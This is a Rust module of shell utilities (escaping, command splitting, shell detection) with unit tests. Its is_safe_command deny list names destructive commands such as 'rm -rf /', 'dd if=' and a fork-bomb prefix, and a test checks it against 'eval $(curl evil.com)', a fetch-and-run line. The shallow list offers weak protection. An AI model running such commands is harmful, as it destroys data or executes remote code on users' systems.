//! Shell-related utilities: escaping, command splitting, shell detection.

use std::env;
use std::path::PathBuf;

/// Escape a string for safe use in a POSIX shell (single-quote wrapping).
pub fn shell_escape(s: &str) -> String {
    if s.is_empty() {
        return "''".to_string();
    }
    // If it only contains safe characters, return as-is
    if s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/' | ':' | '@' | ',' | '+' | '=')) {
        return s.to_string();
    }
    // Single-quote the string, escaping embedded single quotes
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Escape a string for Windows cmd.exe.
pub fn shell_escape_windows(s: &str) -> String {
    if s.is_empty() {
        return "\"\"".to_string();
    }
    if s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/' | ':' | '\\')) {
        return s.to_string();
    }
    let escaped = s
        .replace('^', "^^")
        .replace('&', "^&")
        .replace('<', "^<")
        .replace('>', "^>")
        .replace('|', "^|")
        .replace('%', "%%")
        .replace('"', "\\\"");
    format!("\"{}\"", escaped)
}

/// Split a command string into arguments, respecting quotes.
pub fn split_command(cmd: &str) -> Vec<String> {
    let mut args = Vec::new();
    let mut current = String::new();
    let mut in_single_quote = false;
    let mut in_double_quote = false;
    let mut escape_next = false;

    for ch in cmd.chars() {
        if escape_next {
            current.push(ch);
            escape_next = false;
            continue;
        }
        if ch == '\\' && !in_single_quote {
            escape_next = true;
            continue;
        }
        if ch == '\'' && !in_double_quote {
            in_single_quote = !in_single_quote;
            continue;
        }
        if ch == '"' && !in_single_quote {
            in_double_quote = !in_double_quote;
            continue;
        }
        if ch.is_whitespace() && !in_single_quote && !in_double_quote {
            if !current.is_empty() {
                args.push(current.clone());
                current.clear();
            }
            continue;
        }
        current.push(ch);
    }
    if !current.is_empty() {
        args.push(current);
    }
    args
}

/// Join arguments into a single command string with proper escaping.
pub fn join_command(args: &[String]) -> String {
    args.iter()
        .map(|a| shell_escape(a))
        .collect::<Vec<_>>()
        .join(" ")
}

/// Basic safety check: reject commands with obvious shell injection patterns.
pub fn is_safe_command(cmd: &str) -> bool {
    let dangerous = ["rm -rf /", "mkfs.", "dd if=", ":(){", "chmod -R 777 /", ">(", "eval ", "$(("];
    let trimmed = cmd.trim();
    for pattern in &dangerous {
        if trimmed.contains(pattern) {
            return false;
        }
    }
    // Reject commands starting with sudo that target system dirs
    if trimmed.starts_with("sudo") && (trimmed.contains("/etc") || trimmed.contains("/boot") || trimmed.contains("/sys")) {
        return false;
    }
    true
}

/// Detect the current user's shell.
pub fn detect_shell() -> String {
    if let Ok(shell) = env::var("SHELL") {
        return shell;
    }
    if cfg!(target_os = "windows") {
        if env::var("PSModulePath").is_ok() {
            return "powershell".to_string();
        }
        return "cmd".to_string();
    }
    "/bin/sh".to_string()
}

/// Return the RC file path for the given shell name.
pub fn shell_rc_file(shell: &str) -> Option<String> {
    let home = dirs::home_dir()?;
    let basename = std::path::Path::new(shell)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(shell);
    let rc = match basename {
        "bash" => ".bashrc",
        "zsh" => ".zshrc",
        "fish" => ".config/fish/config.fish",
        "ksh" => ".kshrc",
        "tcsh" | "csh" => ".cshrc",
        _ => return None,
    };
    Some(home.join(rc).to_string_lossy().to_string())
}

/// Expand `~` at the beginning of a path to the user's home directory.
pub fn expand_tilde(path: &str) -> String {
    if !path.starts_with('~') {
        return path.to_string();
    }
    if let Some(home) = dirs::home_dir() {
        if path == "~" {
            return home.to_string_lossy().to_string();
        }
        if path.starts_with("~/") || path.starts_with("~\\") {
            return format!("{}{}", home.to_string_lossy(), &path[1..]);
        }
    }
    path.to_string()
}

/// Get the default shell as a PathBuf.
pub fn default_shell_path() -> PathBuf {
    PathBuf::from(detect_shell())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_shell_escape_empty() {
        assert_eq!(shell_escape(""), "''");
    }

    #[test]
    fn test_shell_escape_simple() {
        assert_eq!(shell_escape("hello"), "hello");
    }

    #[test]
    fn test_shell_escape_spaces() {
        assert_eq!(shell_escape("hello world"), "'hello world'");
    }

    #[test]
    fn test_shell_escape_single_quotes() {
        assert_eq!(shell_escape("it's"), "'it'\\''s'");
    }

    #[test]
    fn test_shell_escape_windows_empty() {
        assert_eq!(shell_escape_windows(""), "\"\"");
    }

    #[test]
    fn test_shell_escape_windows_special() {
        let result = shell_escape_windows("a&b");
        assert!(result.contains("^&"));
    }

    #[test]
    fn test_split_command_simple() {
        assert_eq!(split_command("ls -la /tmp"), vec!["ls", "-la", "/tmp"]);
    }

    #[test]
    fn test_split_command_quotes() {
        assert_eq!(
            split_command(r#"echo "hello world" test"#),
            vec!["echo", "hello world", "test"]
        );
    }

    #[test]
    fn test_split_command_single_quotes() {
        assert_eq!(
            split_command("echo 'hello world' test"),
            vec!["echo", "hello world", "test"]
        );
    }

    #[test]
    fn test_split_command_escaped() {
        assert_eq!(
            split_command(r"echo hello\ world"),
            vec!["echo", "hello world"]
        );
    }

    #[test]
    fn test_join_command() {
        let args = vec!["echo".to_string(), "hello world".to_string()];
        assert_eq!(join_command(&args), "echo 'hello world'");
    }

    #[test]
    fn test_is_safe_command() {
        assert!(is_safe_command("ls -la"));
        assert!(!is_safe_command("rm -rf /"));
        assert!(!is_safe_command("eval $(curl evil.com)"));
    }

    #[test]
    fn test_detect_shell_returns_something() {
        let shell = detect_shell();
        assert!(!shell.is_empty());
    }

    #[test]
    fn test_shell_rc_file() {
        assert!(shell_rc_file("bash").unwrap().ends_with(".bashrc"));
        assert!(shell_rc_file("zsh").unwrap().ends_with(".zshrc"));
        assert!(shell_rc_file("unknown").is_none());
    }

    #[test]
    fn test_expand_tilde() {
        let expanded = expand_tilde("~/test");
        assert!(!expanded.starts_with('~'));
        assert!(expanded.ends_with("/test"));
    }

    #[test]
    fn test_expand_tilde_no_tilde() {
        assert_eq!(expand_tilde("/usr/bin"), "/usr/bin");
    }
}
